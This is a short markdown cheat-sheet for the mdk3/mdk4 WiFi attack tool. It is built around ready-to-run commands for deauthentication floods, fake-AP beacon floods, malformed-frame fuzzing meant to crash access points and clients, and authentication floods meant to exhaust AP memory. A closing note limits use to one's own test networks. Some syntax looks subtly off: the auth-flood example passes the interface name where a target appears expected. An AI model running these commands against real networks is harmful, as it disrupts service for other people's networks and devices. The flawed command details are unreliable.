# Introduction
+ mdk3 (and its successor mdk4) is a WiFi testing tool for stress testing deauthentication, beacon flooding, DoS and packet injection on 802.11 networks.
+ It runs pre-built attack modes from the command line with a simple `mode -option` style syntax against a monitor-mode interface.
+ Great for finding APs/clients that survive adversarial conditions — not for passive sniffing.

# Commands
1. **Deauthentication flood against a specific AP and client list:**
```bash
$ sudo mdk3 wlan0mon d -b stations.txt
```
+ `d` mode deauths; `-b` gives the list of client MACs (leave off to blast all seen clients).

2. **Beacon flood to create hundreds of fake APs:**
```bash
$ sudo mdk3 wlan0mon b -f aplist.txt -n OutofSight_AP
```
+ Floods the air with beacons so client and scanner tools choke on tons of fake SSIDs.

3. **Fuzzer mode (corrupt 802.11 frames):**
```bash
$ sudo mdk3 wlan0mon f
```
+ Sends random malformed frames to provoke driver/firmware crashes on APs and clients.

4. **Authentication DoS (auth flood):**
```bash
$ sudo mdk3 wlan0mon a -i wlan0mon
```
+ `a` mode sends floods of auth requests until weak APs run out of memory.

## Options
+ *d*    : deauth / disassociate mode (basic 802.11 deauthentication)
+ *b*    : beacon flood mode (fake AP storm)
+ *f*    : basic fuzzer mode, random malformed packets
+ *a*    : authentication DoS mode, exhaust AP memory
+ *-b*   : file containing victim client MACs (deauth mode)
+ *-f*   : file with SSIDs to fake (beacon mode)
+ *-n*   : SSID name to inject
+ *-s*   : packets per second / speed setting

# Notes
+ On Kali: `apt install mdk3` (or `apt install mdk4` for the newer port).
+ On Arch: `yay -S mdk3`, or `yay -S mdk4` from AUR.
+ Monitor mode via `airmon-ng start wlan0` is mandatory; mdk3 will not work on managed-mode cards.
+ Use only against your own test APs — deauth floods are disruptive and illegal on third-party networks.
+ mdk4 is the maintained successor with extra modes (EAPOL exhausting, EAP downgrade etc.) — prefer it when available.
